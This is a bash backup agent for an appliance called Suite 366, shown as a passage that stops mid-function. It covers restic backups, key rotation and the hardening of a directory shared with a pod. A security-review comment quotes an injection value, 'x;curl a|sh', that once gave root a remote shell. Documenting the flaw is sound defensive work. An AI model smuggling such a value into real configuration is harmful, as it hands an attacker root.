#!/usr/bin/env bash
# =============================================================================
# Suite 366 — appliance backup agent.
#
#   backup.sh init | run | test | status | snapshots | prune | restore
#             | configure | rotate-key | handle-trigger KIND | install-units
#
# `restore` extracts, and nothing else. `restore --in-place` rebuilds this
# appliance from a snapshot: see do_restore_in_place for the order the steps
# have to happen in and why each guard is there. `rotate-key` replaces the
# repository's encryption key: see KEY ROTATION below.
#
# WHY THIS RUNS ON THE HOST, NOT AS A CronJob
# The one moment a backup matters is the moment the appliance is broken — which
# is exactly when an in-cluster CronJob is not running. This agent also reads
# things no pod can see: $DATA_DIR (values.yaml, the CA *and its private key*)
# and the local-path PVC directories on the node's disk. Hence: root, a systemd
# timer, and restic.
#
# WHAT A BACKUP CONTAINS, and why each piece is in or out
#   postgres  pg_dump -Fc streamed straight into `restic backup --stdin`. A
#             logical dump, so it restores into a fresh Postgres whose password
#             differs — which is the normal case after a reinstall.
#   minio     the PVC directory, with `.minio.sys` and `.rustfs.sys` EXCLUDED
#             (MinIO and RustFS — fresh installs since Oct 2026 — share the
#             on-disk object layout, not the system directory's name). The
#             object directories are self-contained; the system directory is
#             the install's own IAM/config and disk identity, and restoring one
#             install's over another's locks you out of the very data you just
#             restored.
#   config    $DATA_DIR minus models/ (33+ GiB, re-downloadable), cache/ (JIT
#             caches) and ANY file over 32 MiB — values.yaml, llm/.env,
#             update.env, the local CA. See backup_config for the size cap.
#   passbolt  only when the bundled Passbolt is deployed (chart >= 0.13.0):
#             mariadb-dump of its database (every secret, encrypted for its
#             readers) and the keys PVC directory (the server's OpenPGP and JWT
#             keys). Not restored by --in-place: see docs/restore.md.
#   secrets   `secret-<app>` and the cert-manager CA secret, as YAML.
#             See below: this is the part that decides whether a restore works.
#   NOT       redis (sessions/queues), the OnlyOffice PVC (cache), workbench
#             PVCs (per-user scratch, hundreds of GiB), models/, cache/, large
#             files dropped anywhere in $DATA_DIR (named in the run's log).
#
# THE ONE SECRET THAT MATTERS: AUTH_SECRET
# The app derives its at-rest encryption key from AUTH_SECRET (see
# suite-366 serveur/src/lib/encryption.ts). The chart REGENERATES any secret it
# cannot find, so a restore that does not carry AUTH_SECRET over produces a
# database that starts up fine and whose stored provider keys and OAuth tokens
# are permanently unreadable — with no error anywhere. That is why the secrets
# snapshot exists, and why the restore runbook patches AUTH_SECRET before
# touching the data.
#
# APP <-> HOST BRIDGE
# $BACKUP_DIR is hostPath-mounted into drive-app at /appliance-backup (root:1001
# 0770), the same idiom update.sh and support.sh already use:
#   state.json           written by us — read by the admin UI
#   .key-reveal          written by us — the repository key, until acknowledged
#   run-requested        dropped by the app -> systemd .path unit -> `run`
#   test-requested       dropped by the app -> `test`
#   configure-requested  dropped by the app -> `configure` (destination + retention)
#   ack-key-requested    dropped by the app -> the admin has stored the key
#   rotate-key-requested dropped by the app -> `rotate-key`
# The app never holds root and never edits backup.env itself: it asks, we
# validate, and the credentials land in a 0600 file it cannot read back.
#
# THE SHARED DIRECTORY IS HOSTILE GROUND (security review, Oct 2026)
# The pod has WRITE on $BACKUP_DIR, and a review found that enough to get root:
#   • backup.env lived there and was `source`d by root at every run, and the
#     configure payload's access key / secret / region were copied into it
#     UNQUOTED and unchecked — `"secret_key": "x;curl a|sh"` was a root shell;
#   • repo.pass, the restic cache, the lock and the restore staging directory
#     lived there too, where the pod could replace any of them;
#   • state.json.tmp and .key-reveal were written IN PLACE, so a symlink of that
#     name planted by the pod made root overwrite (or chmod) any file it pointed at.
# Hence the split below. Everything root owns is in $PRIVATE_DIR (0700, root
# only, NOT mounted anywhere). The shared directory holds only what the pod must
# read (state.json, .key-reveal) and what it drops (the *-requested triggers);
# root writes into it ONLY by renaming a file prepared in $PRIVATE_DIR over the
# destination (rename replaces a symlink instead of following it), and reads
# from it ONLY after moving the file out of the pod's reach and checking what it
# is. backup.env is read key by key, never executed.
#
# ENCRYPTION
# restic encrypts the repository with a key held ONLY in $PRIVATE_DIR/repo.pass
# (0600) — generated at install, or by `configure` from the UI. Lose it and the
# backups are unreadable: that is the point of the key, and the reason a rented
# appliance escrows it (suite366-fleet) while a sold one ships it on a card in
# the box.
#
# KEY ROTATION (Dec 2026) — so that the customer can make themselves the only
# holder of the key: after an administrator leaves, or on a rented box, to end
# the escrow. restic cannot change a repository's MASTER key: `restic key
# passwd` only re-wraps the same master key under a new password, so anyone who
# kept the old password and a copy of the repository's keys/ directory would
# still read everything, future snapshots included. A real rotation is a new
# repository:
#   1. a new key is generated into repo.pass.next;
#   2. a new repository is created at <destination>/key-<UTC stamp> (a sub-path
#      of the destination: the bucket policies of rented boxes allow nothing
#      else, and restic ignores a sub-directory of a repository it does not own);
#   3. every snapshot is copied into it, i.e. re-encrypted (`restic copy`), the
#      count is compared and `restic check` run;
#   4. a full backup is taken INTO THE NEW repository, with the new key — the
#      proof that the destination, the credentials and the key all agree;
#   5. only then the switch: repo.pass becomes the new key (the old one kept as
#      repo.pass.previous), backup.env points at the new repository, and the new
#      key is revealed to the app exactly like a first key;
#   6. when an administrator confirms they stored it (ack-key), the OLD
#      repository is destroyed: every snapshot forgotten and pruned, then its
#      keys replaced by a throwaway one whose password is never written down,
#      then what is left (config, that one key) deleted where the backend allows.
# Anything that fails before step 5 leaves the box exactly as it was, and the
# half-built repository is destroyed. A box that loses power mid-rotation
# settles it at the next invocation: before the switch it is abandoned, during
# it it is completed — see settle_rotation. The state lives in rotation.state
# (private directory) and reaches the app as state.json's `rotation` object.
# =============================================================================
set -euo pipefail

MODE="${1:-status}"

DATA_DIR="${DATA_DIR:-/opt/suite366}"
BACKUP_DIR="${BACKUP_DIR:-$DATA_DIR/backup}"
# Root-only. Sibling of the shared directory, not inside it: the pod's mount
# stops at $BACKUP_DIR, and $DATA_DIR itself is 0700 root.
PRIVATE_DIR="${BACKUP_PRIVATE_DIR:-$DATA_DIR/backup-private}"
BACKUP_ENV="${BACKUP_ENV:-$PRIVATE_DIR/backup.env}"
PASS_FILE="${PASS_FILE:-$PRIVATE_DIR/repo.pass}"
# Key rotation (see KEY ROTATION above). All three root-only, beside repo.pass.
NEXT_PASS_FILE="$PRIVATE_DIR/repo.pass.next"
PREV_PASS_FILE="$PRIVATE_DIR/repo.pass.previous"
ROTATION_FILE="$PRIVATE_DIR/rotation.state"
STATE_JSON="$BACKUP_DIR/state.json"
LOCK_FILE="$PRIVATE_DIR/.lock"
RESTIC_BIN="${RESTIC_BIN:-$DATA_DIR/bin/restic}"
NAMESPACE="${NAMESPACE:-suite366}"
KUBECONFIG_PATH="${KUBECONFIG_PATH:-/etc/rancher/k3s/k3s.yaml}"
# runAsUser / the gid of the drive-app container in the chart. The uid decides
# which trigger files are the pod's own; the gid lets it read the shared files.
APP_UID="${APP_UID:-1001}"
APP_GID="${APP_GID:-1001}"
# Overridable so install-units can be exercised without root or a live systemd.
# It is the one part of this agent that writes outside $DATA_DIR, and an untested
# unit file is a timer that silently never fires.
SYSTEMD_DIR="${SYSTEMD_DIR:-/etc/systemd/system}"

c_b="\033[1m"; c_g="\033[32m"; c_y="\033[33m"; c_r="\033[31m"; c_0="\033[0m"
log()  { printf "${c_g}==>${c_0} ${c_b}%s${c_0}\n" "$*"; }
info() { printf "    %s\n" "$*"; }
warn() { printf "${c_y}!!  %s${c_0}\n" "$*"; }
die()  { printf "${c_r}xx  %s${c_0}\n" "$*" >&2; exit 1; }
have() { command -v "$1" >/dev/null 2>&1; }

[[ "$(id -u)" == "0" ]] || die "Run as root (sudo)."

# --- the private directory ------------------------------------------------------
ensure_private_dir() {
  if [[ -L "$PRIVATE_DIR" || ( -e "$PRIVATE_DIR" && ! -d "$PRIVATE_DIR" ) ]]; then
    die "$PRIVATE_DIR exists and is not a directory — refusing to use it."
  fi
  mkdir -p "$PRIVATE_DIR"
  chown root:root "$PRIVATE_DIR" 2>/dev/null || true
  chmod 0700 "$PRIVATE_DIR"
  migrate_private_files
}

# Is this a file THIS agent wrote? A regular file (a symlink is followed by
# every other test, which is the whole trick), owned by the uid running here,
# and small enough to be one of ours. The size cap is what stops a pod-planted
# multi-gigabyte "state.json" from being read into a variable.
own_regular_file() { # own_regular_file PATH [MAX_BYTES]
  local f="$1" max="${2:-65536}"
  [[ ! -L "$f" && -f "$f" && -O "$f" ]] || return 1
  (( $(stat -c %s -- "$f") <= max ))
}

# One-time move of what used to live in the shared directory, so a box that
# already has backup.env / repo.pass there keeps working through the update that
# brings this agent. Only a file this agent itself wrote is taken: the pod can
# create anything in there, and migrating its file would be adopting it.
migrate_private_files() {
  local name src dst
  for name in backup.env repo.pass; do
    src="$BACKUP_DIR/$name"; dst="$PRIVATE_DIR/$name"
    [[ -e "$src" || -L "$src" ]] || continue
    if ! own_regular_file "$src"; then
      warn "$src is not a file this agent wrote — removed unread."
      rm -rf -- "$src"
    elif [[ ! -e "$dst" ]]; then
      mv -fT -- "$src" "$dst" && chmod 0600 "$dst"
      info "$name moved out of the shared directory into $PRIVATE_DIR"
    elif cmp -s -- "$src" "$dst"; then
      rm -f -- "$src"
    elif [[ "$name" == "repo.pass" ]]; then
      # Two different keys is a situation to look at, not to resolve by
      # deleting one of them: the one in use is $dst, the other may be the
      # only way to read older snapshots.
      warn "$src differs from $dst — left in place; this agent uses $dst."
    else
      rm -f -- "$src"
    fi
  done
  # The restic and kubectl caches, and the old lock: nothing in them is worth
  # keeping, and all of them were writable by the pod.
  local stale
  for stale in cache .cache .kube .lock; do
    [[ -e "$BACKUP_DIR/$stale" || -L "$BACKUP_DIR/$stale" ]] && rm -rf -- "${BACKUP_DIR:?}/$stale"
  done
  :
}

ensure_private_dir

# Destination + retention live in backup.env (written by lib/backup.sh at
# install time, or by this agent when the app UI configures it). Read BEFORE
# the defaults below so an operator editing that file wins — and read key by
# key, never sourced: the file carries values that came out of a JSON payload
# the pod wrote, and `source` would run anything they contained as root. The
# keys are an allow-list; a quoted value (a hand-edit) loses its quotes.
load_backup_env() {
  own_regular_file "$BACKUP_ENV" || return 0
  local k v
  while IFS='=' read -r k v; do
    case "$k" in
      BACKUP_REPO|BACKUP_S3_ACCESS_KEY|BACKUP_S3_SECRET_KEY|BACKUP_S3_REGION|\
      BACKUP_KEEP_DAILY|BACKUP_KEEP_WEEKLY|BACKUP_KEEP_MONTHLY|BACKUP_SCHEDULE|\
      NAMESPACE|KUBECONFIG_PATH|RESTIC_BIN|PG_DEPLOY|MINIO_PVC) ;;
      *) continue ;;
    esac
    case "$v" in
      \"*\") v="${v#\"}"; v="${v%\"}" ;;
      \'*\') v="${v#\'}"; v="${v%\'}" ;;
    esac
    printf -v "$k" '%s' "$v"
  done < "$BACKUP_ENV"
}
load_backup_env

BACKUP_REPO="${BACKUP_REPO:-}"
# These three were missing, and only the FIRST configuration from the UI hit
# it: with no backup.env yet, nothing defines them, and `set -u` killed the
# agent inside the systemd unit before it could write anything. Every test had
# created backup.env first, so the one path a new box actually takes was the
# one never exercised.
BACKUP_S3_ACCESS_KEY="${BACKUP_S3_ACCESS_KEY:-}"
BACKUP_S3_SECRET_KEY="${BACKUP_S3_SECRET_KEY:-}"
BACKUP_S3_REGION="${BACKUP_S3_REGION:-}"
BACKUP_KEEP_DAILY="${BACKUP_KEEP_DAILY:-7}"
BACKUP_KEEP_WEEKLY="${BACKUP_KEEP_WEEKLY:-4}"
BACKUP_KEEP_MONTHLY="${BACKUP_KEEP_MONTHLY:-6}"
# Per-file cap of the config snapshot, in MiB. Environment only: backup.env
# cannot set it (load_backup_env takes a fixed list of keys). See backup_config.
BACKUP_CONFIG_MAX_FILE_MB="${BACKUP_CONFIG_MAX_FILE_MB:-32}"
BACKUP_SCHEDULE="${BACKUP_SCHEDULE:-02:40}"
# Resource discovery. Derived from the cluster by default (so renaming appName
# does not silently break the backup), overridable when discovery guesses wrong.
PG_DEPLOY="${PG_DEPLOY:-}"
MINIO_PVC="${MINIO_PVC:-}"
# The bundled Passbolt (chart >= 0.13.0, passbolt.enabled). Absent on most
# boxes, and that is not a failure: see backup_passbolt.
PASSBOLT_DB_DEPLOY="${PASSBOLT_DB_DEPLOY:-}"
PASSBOLT_KEYS_PVC="${PASSBOLT_KEYS_PVC:-}"

# Key rotation state, same discipline as backup.env: a file only this agent
# writes, in the private directory, read back key by key against an allow-list.
#   ROT_STATUS     idle | running | awaiting_ack | deleting | failed
#   ROT_STEP       where it is (running: copying, verifying, switching) or where
#                  it failed; deleting_old = the new key is in use and only the
#                  old repository's destruction is pending
#   ROT_OLD_REPO   the repository being replaced, until it is destroyed
#   ROT_NEW_REPO   the repository being built
#   KEY_ROTATED_AT when the key in use was switched in by a rotation ("" = the
#                  key from the install, or from the first configuration)
ROT_STATUS="idle"; ROT_STEP=""; ROT_STARTED=""; ROT_FINISHED=""; ROT_ERROR=""
ROT_BY=""; ROT_SNAPSHOTS=0; ROT_OLD_REPO=""; ROT_NEW_REPO=""; KEY_ROTATED_AT=""
load_rotation_state() {
  own_regular_file "$ROTATION_FILE" || return 0
  local k v
  while IFS='=' read -r k v; do
    case "$k" in
      ROT_STATUS|ROT_STEP|ROT_STARTED|ROT_FINISHED|ROT_ERROR|ROT_BY|ROT_SNAPSHOTS|\
      ROT_OLD_REPO|ROT_NEW_REPO|KEY_ROTATED_AT) printf -v "$k" '%s' "$v" ;;
    esac
  done < "$ROTATION_FILE"
  case "$ROT_STATUS" in
    idle|running|awaiting_ack|deleting|failed) ;;
    *) ROT_STATUS="idle" ;;
  esac
  [[ "$ROT_SNAPSHOTS" =~ ^[0-9]{1,6}$ ]] || ROT_SNAPSHOTS=0
  :
}
load_rotation_state

save_rotation_state() {
  local tmp
  tmp="$(mktemp "$PRIVATE_DIR/rotation.state.XXXXXX")"
  # One line per value, always: the reader splits on newlines.
  ROT_ERROR="${ROT_ERROR//$'\n'/ }"
  {
    printf '# Suite 366 — backup key rotation. Written by backup.sh, read key by key, never sourced.\n'
    printf '%s=%s\n' \
      ROT_STATUS "$ROT_STATUS" \
      ROT_STEP "$ROT_STEP" \
      ROT_STARTED "$ROT_STARTED" \
      ROT_FINISHED "$ROT_FINISHED" \
      ROT_ERROR "$ROT_ERROR" \
      ROT_BY "$ROT_BY" \
      ROT_SNAPSHOTS "$ROT_SNAPSHOTS" \
      ROT_OLD_REPO "$ROT_OLD_REPO" \
      ROT_NEW_REPO "$ROT_NEW_REPO" \
      KEY_ROTATED_AT "$KEY_ROTATED_AT"
  } > "$tmp"
  chmod 0600 "$tmp"
  mv -fT -- "$tmp" "$ROTATION_FILE"
}

export KUBECONFIG="$KUBECONFIG_PATH"

kc()   { k3s kubectl "$@"; }
# Same definition as lib/common.sh. Duplicated rather than sourced: backup.sh is
# fetched and run standalone, including from a signed package, and must not
# depend on the installer's tree being present.
tty_usable() { (exec </dev/tty) >/dev/null 2>&1; }
now_utc() { date -u '+%Y-%m-%dT%H:%M:%SZ'; }

# Same minimal flat-JSON reader as update.sh and support.sh — one idiom for the
# whole appliance, and no jq dependency to guarantee across OS images.
json_get()     { sed -n 's/.*"'"$1"'"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p' | head -1; }
json_get_num() { sed -n 's/.*"'"$1"'"[[:space:]]*:[[:space:]]*\([0-9][0-9]*\).*/\1/p' | head -1; }

json_esc() {
  local s=${1//\\/\\\\}
  s=${s//\"/\\\"}
  s=${s//$'\n'/\\n}
  s=${s//$'\t'/\\t}
  printf '%s' "$s"
}

# A repository URL may legitimately carry credentials (s3:https://key:secret@…).
# state.json is world-readable so the app can display it — strip anything
# between the scheme and an @ before it is ever written or logged.
redact_repo() { # redact_repo URL
  # Two forms, and the second is the one that matters in practice:
  #   rest:https://user:pass@host/…   credentials after //
  #   s3:AKIA…:secret@endpoint/…      credentials straight after the scheme
  # Only the second is what an operator actually types for S3, and an earlier
  # version of this function handled only the first — so the access key and the
  # secret went into state.json, which is world-readable in the bridge directory
  # and rendered in the admin UI. A bare `user@host` (sftp) is left alone: it is
  # not a credential, and hiding it would only make the destination unreadable.
  printf '%s' "$1" \
    | sed -E 's#(//)[^/@]*:[^/@]*@#\1<redacted>@#' \
    | sed -E 's#^([A-Za-z0-9]+:)[^/@]*:[^/@]*@#\1<redacted>@#'
}

ensure_backup_dir() {
  mkdir -p "$BACKUP_DIR"
  # root:APP_GID 0770, matching $DATA_DIR/updates: lot C mounts this directory
  # into drive-app so the UI can read state.json and drop config requests, and
  # k8s does not fsGroup-chown a hostPath.
  chown "root:$APP_GID" "$BACKUP_DIR" 2>/dev/null || true
  chmod 0770 "$BACKUP_DIR"
}

# --- writing into, and reading from, the shared directory ----------------------
# The ONLY way a file reaches the shared directory: prepared in $PRIVATE_DIR
# (mode and owner set there, where the pod cannot see it), then renamed over
# the destination. rename(2) replaces a symlink rather than following it, and
# `-T` refuses to descend into a directory the pod may have put at that name.
# Never chmod or chown a path inside the shared directory: both follow symlinks.
publish_shared_file() { # publish_shared_file SRC_IN_PRIVATE_DIR MODE OWNER DEST
  local src="$1" mode="$2" owner="$3" dest="$4"
  chown "$owner" "$src" 2>/dev/null || true
  chmod "$mode" "$src"
  mv -fT -- "$src" "$dest"
}

# A trigger is consumed by renaming it out of the shared directory FIRST — from
# that moment the pod can no longer swap it for something else — and only then
# looked at. What comes back on stdout is a path in $PRIVATE_DIR that is safe
# to read; anything that is not a small regular file owned by the pod (or by
# root) is logged and deleted unread. The warnings go to STDERR: callers run
# this inside $(…), and on stdout the reason would vanish into the variable.
consume_trigger() { # consume_trigger KIND -> PATH (empty + non-zero when there is nothing to read)
  local src="$BACKUP_DIR/$1-requested" dst="$PRIVATE_DIR/$1-requested.$$"
  [[ -e "$src" || -L "$src" ]] || return 1
  mv -fT -- "$src" "$dst" 2>/dev/null || { rm -rf -- "$src"; return 1; }
  if [[ -L "$dst" || ! -f "$dst" ]]; then
    warn "$1-requested is not a regular file — refused and removed unread." >&2
    rm -rf -- "$dst"; return 1
  fi
  if [[ ! -O "$dst" && "$(stat -c %u -- "$dst")" != "$APP_UID" ]]; then
    warn "$1-requested is owned by uid $(stat -c %u -- "$dst"), neither the app nor root — refused and removed unread." >&2
    rm -f -- "$dst"; return 1
  fi
  if (( $(stat -c %s -- "$dst") > 65536 )); then
    warn "$1-requested is larger than 64 KiB — refused and removed unread." >&2
    rm -f -- "$dst"; return 1
  fi
  printf '%s' "$dst"
}

# --- restic invocation --------------------------------------------------------
# HOME and RESTIC_CACHE_DIR are not optional. Under systemd there is no HOME,
# and restic >= 0.19 refuses to run without a usable cache directory rather
# than falling back to a temp one — a backup that works by hand and fails from
# the timer is exactly the failure this avoids. Both point into the private
# directory: the kubectl discovery cache and restic's index cache are files
# root reads back, and the pod must not be the one writing them.
restic_env() {
  export HOME="$PRIVATE_DIR"
  export XDG_CACHE_HOME="$PRIVATE_DIR/cache"
  export RESTIC_CACHE_DIR="$PRIVATE_DIR/cache"
  export RESTIC_REPOSITORY="$BACKUP_REPO"
  export RESTIC_PASSWORD_FILE="$PASS_FILE"
  mkdir -p "$RESTIC_CACHE_DIR"; chmod 0700 "$RESTIC_CACHE_DIR"
  # S3-compatible destinations read the standard AWS names. Set from the
  # BACKUP_S3_* pair when present so backup.env needs only one naming scheme.
  [[ -n "${BACKUP_S3_ACCESS_KEY:-}" ]] && export AWS_ACCESS_KEY_ID="$BACKUP_S3_ACCESS_KEY"
  [[ -n "${BACKUP_S3_SECRET_KEY:-}" ]] && export AWS_SECRET_ACCESS_KEY="$BACKUP_S3_SECRET_KEY"
  [[ -n "${BACKUP_S3_REGION:-}"     ]] && export AWS_DEFAULT_REGION="$BACKUP_S3_REGION"
  :
}

res() { "$RESTIC_BIN" "$@"; }

require_restic() {
  [[ -x "$RESTIC_BIN" ]] || die "restic not found at $RESTIC_BIN (re-run install.sh, or set RESTIC_BIN)."
}

# Is this box configured to back up at all? A fresh appliance is not: the
# destination is a customer decision. Callers distinguish "nothing to do" from
# "broken", because a timer that fails nightly on an unconfigured box trains
# everyone to ignore it.
has_destination() { [[ -n "$BACKUP_REPO" ]]; }
has_key()         { [[ -s "$PASS_FILE" ]]; }
configured()      { has_destination && has_key; }

# Which of the two is missing, in words. Reporting "no destination configured"
# on a box whose destination IS set — because the repository key was never
# generated — sends whoever reads it to fix the wrong thing.
unconfigured_reason() {
  if ! has_destination && ! has_key; then printf 'no destination and no repository key'
  elif ! has_destination;                then printf 'no destination configured'
  else                                        printf 'no repository key on this appliance'
  fi
}

# The key, and ONLY until the admin says they have stored it. Written into a
# file the pod can read, because a key nobody ever sees is a backup nobody can
# restore — the exact failure this whole feature exists to prevent. It is the
# same ceremony install.sh performs on a terminal, performed in the browser
# instead, because a box that grew its backup agent from the update channel has
# no terminal moment left.
REVEAL_FILE="${REVEAL_FILE:-$BACKUP_DIR/.key-reveal}"
# Read back only when it is the file WE put there. The pod can rename its own
# file to this name — a symlink to repo.pass, or to /etc/shadow — and the
# content lands in state.json, which is 0644 in a directory the pod reads.
reveal_pending() { own_regular_file "$REVEAL_FILE" 256 && cat "$REVEAL_FILE" || true; }

# 0640 root:app-group: readable by the pod that must display it, by nobody
# else, and only until it is acknowledged. Prepared in the private directory
# and renamed into place — see publish_shared_file.
publish_reveal() { # publish_reveal KEY
  local tmp
  tmp="$(mktemp "$PRIVATE_DIR/.key-reveal.XXXXXX")"
  printf '%s' "$1" > "$tmp"
  publish_shared_file "$tmp" 0640 "root:$APP_GID" "$REVEAL_FILE"
}

# Generate the repository key if this appliance has none. Never regenerates:
# a second key silently orphans every existing snapshot.
ensure_key() { # ensure_key REQUESTED_BY
  has_key && return 0
  have openssl || { warn "openssl missing — cannot generate a repository key."; return 1; }
  local key
  key="$(openssl rand -base64 32)"
  ( umask 077; printf '%s\n' "$key" > "$PASS_FILE" )
  chmod 0600 "$PASS_FILE"
  publish_reveal "$key"
  log "Repository key generated (requested by ${1:-unknown})"
  warn "It is shown ONCE, in the app, to the appliance administrators, and stored"
  warn "  nowhere else (it decrypts EVERY organisation's data). Without it the"
  warn "  backups cannot be read — not by the customer, not by us."
  return 0
}

# The admin pressed "I have stored it". After a rotation that is also the go
# to destroy the old repository: the new key now exists somewhere other than
# this disk, so the old one can stop working. (The app makes the admin paste
# the new key back before it sends this — a check it can do on its own, since
# it is the one displaying the key.)
do_ack_key() {
  ensure_backup_dir
  rm -f "$REVEAL_FILE"
  info "repository key acknowledged — it is not shown again."
  load_previous_state
  if [[ "$ROT_STATUS" != "awaiting_ack" ]]; then
    write_state_json
    return 0
  fi
  ROT_STATUS="deleting"; ROT_STEP="deleting_old"; ROT_ERROR=""
  save_rotation_state
  write_state_json
  # Waits for a backup in progress rather than failing: the confirmation was
  # given, and the destruction must not depend on clicking at the right time.
  exec 9>"$LOCK_FILE"
  flock 9
  delete_old_repository
}

key_fingerprint() {
  [[ -s "$PASS_FILE" ]] || return 0
  sha256sum "$PASS_FILE" | cut -c1-12
}

# --- state.json (read by `status`, and by the app UI in lot C) ----------------
STATE_STATUS="unknown"; STATE_ERROR=""; STATE_STARTED=""; STATE_FINISHED=""
STATE_SNAPSHOTS="[]"; STATE_REPO_SIZE=""
write_state_json() {
  ensure_backup_dir
  # The temp file is NOT $STATE_JSON.tmp in the shared directory: a symlink of
  # that name planted by the pod made `cat >` write through it, as root, to
  # whatever it pointed at. It is prepared in $PRIVATE_DIR and renamed over.
  local tmp cfg=false
  tmp="$(mktemp "$PRIVATE_DIR/state.json.XXXXXX")"
  configured && cfg=true
  # `rotation` stays AFTER `last_run`: load_previous_state, do_status and
  # suite366-fleet read "status" / "started_at" / "error" with a first-match
  # sed, and must keep finding last_run's.
  cat > "$tmp" <<EOF
{
  "schema": 1,
  "configured": $cfg,
  "repository": "$(json_esc "$(redact_repo "$BACKUP_REPO")")",
  "key_fingerprint": "$(json_esc "$(key_fingerprint)")",
  "key_present": $([[ -s "$PASS_FILE" ]] && echo true || echo false),
  "key_reveal": "$(json_esc "$(reveal_pending)")",
  "restic_present": $([[ -x "$RESTIC_BIN" ]] && echo true || echo false),
  "restic_version": "$(json_esc "$([[ -x "$RESTIC_BIN" ]] && "$RESTIC_BIN" version 2>/dev/null | awk '{print $2}' | head -1)")",
  "updated_at": "$(now_utc)",
  "schedule": "$(json_esc "$BACKUP_SCHEDULE")",
  "retention": {
    "daily": $BACKUP_KEEP_DAILY,
    "weekly": $BACKUP_KEEP_WEEKLY,
    "monthly": $BACKUP_KEEP_MONTHLY
  },
  "last_run": {
    "status": "$(json_esc "$STATE_STATUS")",
    "started_at": "$(json_esc "$STATE_STARTED")",
    "finished_at": "$(json_esc "$STATE_FINISHED")",
    "error": "$(json_esc "$STATE_ERROR")"
  },
  "key_rotated_at": "$(json_esc "$KEY_ROTATED_AT")",
  "rotation": {
    "status": "$(json_esc "$ROT_STATUS")",
    "step": "$(json_esc "$ROT_STEP")",
    "started_at": "$(json_esc "$ROT_STARTED")",
    "finished_at": "$(json_esc "$ROT_FINISHED")",
    "error": "$(json_esc "$ROT_ERROR")",
    "requested_by": "$(json_esc "$ROT_BY")",
    "snapshots": $ROT_SNAPSHOTS
  },
  "repo_size": "$(json_esc "$STATE_REPO_SIZE")",
  "snapshots": $STATE_SNAPSHOTS
}
EOF
  publish_shared_file "$tmp" 0644 root:root "$STATE_JSON"
}

# Preserve the previous run's outcome when writing state for a reason other
# than a run (e.g. `test`), so a connectivity check does not erase the record
# of last night's backup. Only our own file is read: a state.json the pod
# replaced is ignored, and the next write replaces it in turn.
load_previous_state() {
  own_regular_file "$STATE_JSON" || return 0
  STATE_STATUS="$(sed -n 's/.*"status": *"\([^"]*\)".*/\1/p' "$STATE_JSON" | head -1)"
  STATE_STARTED="$(sed -n 's/.*"started_at": *"\([^"]*\)".*/\1/p' "$STATE_JSON" | head -1)"
  STATE_FINISHED="$(sed -n 's/.*"finished_at": *"\([^"]*\)".*/\1/p' "$STATE_JSON" | head -1)"
  STATE_ERROR="$(sed -n 's/.*"error": *"\([^"]*\)".*/\1/p' "$STATE_JSON" | head -1)"
  :
}

# --- resource discovery -------------------------------------------------------
# By name pattern rather than a hardcoded `drive-postgres`: the chart derives
# every resource name from `appName`, so a deployment that sets it to something
# else would otherwise back up nothing at all — silently.
discover_pg() {
  [[ -n "$PG_DEPLOY" ]] && { printf '%s' "$PG_DEPLOY"; return 0; }
  # `|| true`: grep exits 1 when nothing matches, and under `set -o pipefail`
  # that killed the caller before its own `|| die` could say so.
  kc -n "$NAMESPACE" get deploy -o name 2>/dev/null \
    | sed -n 's|^deployment.apps/||p' | grep -- '-postgres$' | head -1 || true
}

discover_minio_pvc() {
  [[ -n "$MINIO_PVC" ]] && { printf '%s' "$MINIO_PVC"; return 0; }
  kc -n "$NAMESPACE" get pvc -o name 2>/dev/null \
    | sed -n 's|^persistentvolumeclaim/||p' | grep -- '-minio-pvc$' | head -1
}

discover_passbolt_db() {
  [[ -n "$PASSBOLT_DB_DEPLOY" ]] && { printf '%s' "$PASSBOLT_DB_DEPLOY"; return 0; }
  kc -n "$NAMESPACE" get deploy -o name 2>/dev/null \
    | sed -n 's|^deployment.apps/||p' | grep -- '-passbolt-mariadb$' | head -1 || true
}

discover_passbolt_keys_pvc() {
  [[ -n "$PASSBOLT_KEYS_PVC" ]] && { printf '%s' "$PASSBOLT_KEYS_PVC"; return 0; }
  kc -n "$NAMESPACE" get pvc -o name 2>/dev/null \
    | sed -n 's|^persistentvolumeclaim/||p' | grep -- '-passbolt-keys$' | head -1 || true
}

# local-path publishes a `local` volume; older provisioners used hostPath.
# Try both rather than assume.
pvc_host_path() { # pvc_host_path PVC_NAME
  local pvc="$1" pv path
  pv="$(kc -n "$NAMESPACE" get pvc "$pvc" -o jsonpath='{.spec.volumeName}' 2>/dev/null || true)"
  [[ -n "$pv" ]] || return 1
  path="$(kc get pv "$pv" -o jsonpath='{.spec.local.path}' 2>/dev/null || true)"
  [[ -n "$path" ]] || path="$(kc get pv "$pv" -o jsonpath='{.spec.hostPath.path}' 2>/dev/null || true)"
  [[ -n "$path" ]] || return 1
  printf '%s' "$path"
}

# --- the four backup units ----------------------------------------------------
# The password never leaves the cluster and never appears in an argv: the
# postgres pod already holds POSTGRES_* in its environment, so the dump command
# reads them there.
#
# The dump lands in a file BEFORE restic sees it. It used to be piped straight
# into `restic backup --stdin`, and restic reads nothing until it has locked the
# repository and loaded the index from S3: the `kubectl exec` stream sat blocked
# behind it long enough for the API server to reset the connection, and the
# nightly run on gb10-812nqm4 failed with a truncated dump on 4 of 8 nights
# (2026-10-10 → 10-14). The dump itself takes 0.2 s for 21 MB; it was never the
# slow part. A file in $PRIVATE_DIR (root, 0700) decouples the two, and a short
# retry covers an API server that really did drop one stream.
dump_postgres() { # dump_postgres DEPLOY FILE -> 0 when FILE holds a complete dump
  local deploy="$1" out="$2" try
  for try in 1 2 3; do
    if ( umask 077; kc -n "$NAMESPACE" exec "deploy/$deploy" -- \
           sh -c 'PGPASSWORD="$POSTGRES_PASSWORD" pg_dump -U "$POSTGRES_USER" -d "$POSTGRES_DB" -Fc' \
           > "$out" ) && [[ "$(head -c 5 "$out" 2>/dev/null)" == "PGDMP" ]]
    then
      return 0
    fi
    warn "pg_dump attempt $try/3 failed."
    [[ $try -lt 3 ]] && sleep "${PG_DUMP_RETRY_DELAY:-5}"
  done
  rm -f "$out"
  return 1
}

backup_postgres() {
  local deploy dump="$PRIVATE_DIR/postgres.dump.partial"
  deploy="$(discover_pg)"
  [[ -n "$deploy" ]] || { warn "no *-postgres deployment in ns/$NAMESPACE — skipping the database."; return 1; }
  info "postgres: pg_dump from deploy/$deploy"
  # A pg_dump that dies mid-stream still leaves a storable TRUNCATED file. That
  # is the worst outcome available — it looks like a successful backup until
  # someone restores it — so it fails the run rather than warning inside a
  # success. dump_postgres only returns 0 on a clean exit with the magic bytes.
  if ! dump_postgres "$deploy" "$dump"; then
